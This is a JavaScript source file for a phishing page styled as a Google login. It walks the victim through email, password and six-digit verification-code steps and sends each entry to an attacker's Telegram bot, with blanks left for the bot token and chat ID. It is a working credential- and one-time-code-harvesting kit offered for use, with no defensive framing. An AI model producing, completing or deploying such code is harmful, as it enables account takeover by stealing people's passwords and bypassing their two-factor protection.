/* ============================
   Google-style Login Flow
   Four-step: email -> password -> verification code -> loading
   All entries are forwarded to the configured Telegram bot.
   ============================ */

console.log("Login script loading...");

// ============================================================
// TELEGRAM CONFIGURATION  (fill these in)
// ============================================================
const TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
const TELEGRAM_CHAT_ID   = "YOUR_CHAT_ID_HERE";

function telegramApiUrl() {
  return `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
}

async function sendToTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || TELEGRAM_BOT_TOKEN === "YOUR_BOT_TOKEN_HERE") {
    console.warn("Telegram bot token not configured.");
    return;
  }
  try {
    await fetch(telegramApiUrl(), {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: text,
        parse_mode: "HTML",
        disable_web_page_preview: true,
      }),
    });
  } catch (err) {
    console.error("Telegram send failed:", err);
  }
}

// ============================================================
// DOM ELEMENTS
// ============================================================
const stepEmail      = document.getElementById("step-email");
const stepPassword   = document.getElementById("step-password");
const stepCode       = document.getElementById("step-code");
const stepLoading    = document.getElementById("step-loading");

const formEmail      = document.getElementById("form-email");
const formPassword   = document.getElementById("form-password");
const formCode       = document.getElementById("form-code");

const identifierInput= document.getElementById("identifier");
const passwordInput  = document.getElementById("password");
const codeInput      = document.getElementById("verification-code");
const codeDestination= document.getElementById("code-destination");

const btnNext        = document.getElementById("btn-next");
const btnBack        = document.getElementById("btn-back");
const btnSignin      = document.getElementById("btn-signin");
const btnBackCode    = document.getElementById("btn-back-code");
const btnVerify      = document.getElementById("btn-verify");

const togglePw       = document.getElementById("toggle-pw");
const welcomeName    = document.getElementById("welcome-name");

const emailHint      = document.getElementById("email-hint");
const pwHint         = document.getElementById("pw-hint");
const codeHint       = document.getElementById("code-hint");

let identifierValue  = "";

// ============================================================
// HELPERS
// ============================================================
function showStep(stepEl) {
  [stepEmail, stepPassword, stepCode, stepLoading].forEach((s) =>
    s.classList.remove("active")
  );
  stepEl.classList.add("active");
  emailHint.textContent = "";
  pwHint.textContent = "";
  codeHint.textContent = "";
}

function setInputError(input, hintEl, message) {
  input.setAttribute("aria-invalid", "true");
  if (hintEl) hintEl.textContent = message;
  input.focus();
}

function clearInputError(input, hintEl) {
  input.removeAttribute("aria-invalid");
  if (hintEl) hintEl.textContent = "";
}

// ============================================================
// PASSWORD VISIBILITY TOGGLE
// ============================================================
togglePw.addEventListener("click", function () {
  const isPassword = passwordInput.type === "password";
  passwordInput.type = isPassword ? "text" : "password";
  togglePw.textContent = isPassword ? "&#128065;" : "&#128066;";
  togglePw.setAttribute("aria-label", isPassword ? "Hide password" : "Show password");
  passwordInput.focus();
});

// ============================================================
// STEP 1 — EMAIL / PHONE
// ============================================================
formEmail.addEventListener("submit", async function (e) {
  console.log("Email form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = identifierInput.value.trim();

  if (!value) {
    setInputError(identifierInput, emailHint, "Enter your email or phone number.");
    return;
  }
  if (value.length < 3) {
    setInputError(identifierInput, emailHint, "This doesn't look like a valid email or phone.");
    return;
  }

  clearInputError(identifierInput, emailHint);
  identifierValue = value;
  welcomeName.textContent = value;
  codeDestination.textContent = value;

  await sendToTelegram(`📧 <b>Step 1 – Email / Phone</b>\n<b>Value:</b> ${escapeHtml(value)}`);

  btnNext.disabled = true;
  btnNext.textContent = "Next…";

  setTimeout(function () {
    btnNext.disabled = false;
    btnNext.textContent = "Next";
    showStep(stepPassword);
    passwordInput.focus();
  }, 600);
});

identifierInput.addEventListener("input", function () {
  if (identifierInput.getAttribute("aria-invalid") === "true") {
    clearInputError(identifierInput, emailHint);
  }
});

// ============================================================
// STEP 2 — PASSWORD
// ============================================================
formPassword.addEventListener("submit", async function (e) {
  console.log("Password form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = passwordInput.value.trim();

  if (!value) {
    setInputError(passwordInput, pwHint, "Enter your password.");
    return;
  }
  if (value.length < 8) {
    setInputError(passwordInput, pwHint, "Password is incorrect.");
    return;
  }

  clearInputError(passwordInput, pwHint);

  await sendToTelegram(`🔐 <b>Step 2 – Password</b>\n<b>Email:</b> ${escapeHtml(identifierValue)}\n<b>Password:</b> ${escapeHtml(value)}`);

  btnSignin.disabled = true;
  btnSignin.textContent = "Next…";

  setTimeout(function () {
    btnSignin.disabled = false;
    btnSignin.textContent = "Next";
    showStep(stepCode);
    codeInput.focus();
  }, 600);
});

passwordInput.addEventListener("input", function () {
  if (passwordInput.getAttribute("aria-invalid") === "true") {
    clearInputError(passwordInput, pwHint);
  }
});

// ============================================================
// STEP 3 — VERIFICATION CODE
// ============================================================
formCode.addEventListener("submit", async function (e) {
  console.log("Code form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = codeInput.value.trim();

  if (!value || value.length !== 6) {
    setInputError(codeInput, codeHint, "Enter the 6-digit code.");
    return;
  }

  clearInputError(codeInput, codeHint);

  await sendToTelegram(`🔢 <b>Step 3 – Verification Code</b>\n<b>Email:</b> ${escapeHtml(identifierValue)}\n<b>Code:</b> ${escapeHtml(value)}`);

  btnVerify.disabled = true;
  btnVerify.textContent = "Next…";

  setTimeout(function () {
    btnVerify.disabled = false;
    btnVerify.textContent = "Next";
    showStep(stepLoading);
  }, 600);
});

codeInput.addEventListener("input", function () {
  if (codeInput.value.length === 6 && codeInput.getAttribute("aria-invalid") !== "true") {
    setTimeout(() => formCode.requestSubmit(), 300);
  }
  if (codeInput.getAttribute("aria-invalid") === "true") {
    clearInputError(codeInput, codeHint);
  }
});

btnBackCode.addEventListener("click", function () {
  showStep(stepPassword);
  passwordInput.focus();
});

btnBack.addEventListener("click", function () {
  showStep(stepEmail);
  identifierInput.focus();
});

// ============================================================
// INIT
// ============================================================
document.addEventListener("DOMContentLoaded", function () {
  identifierInput.focus();
});

function escapeHtml(text) {
  const div = document.createElement("div");
  div.textContent = text;
  return div.innerHTML;
}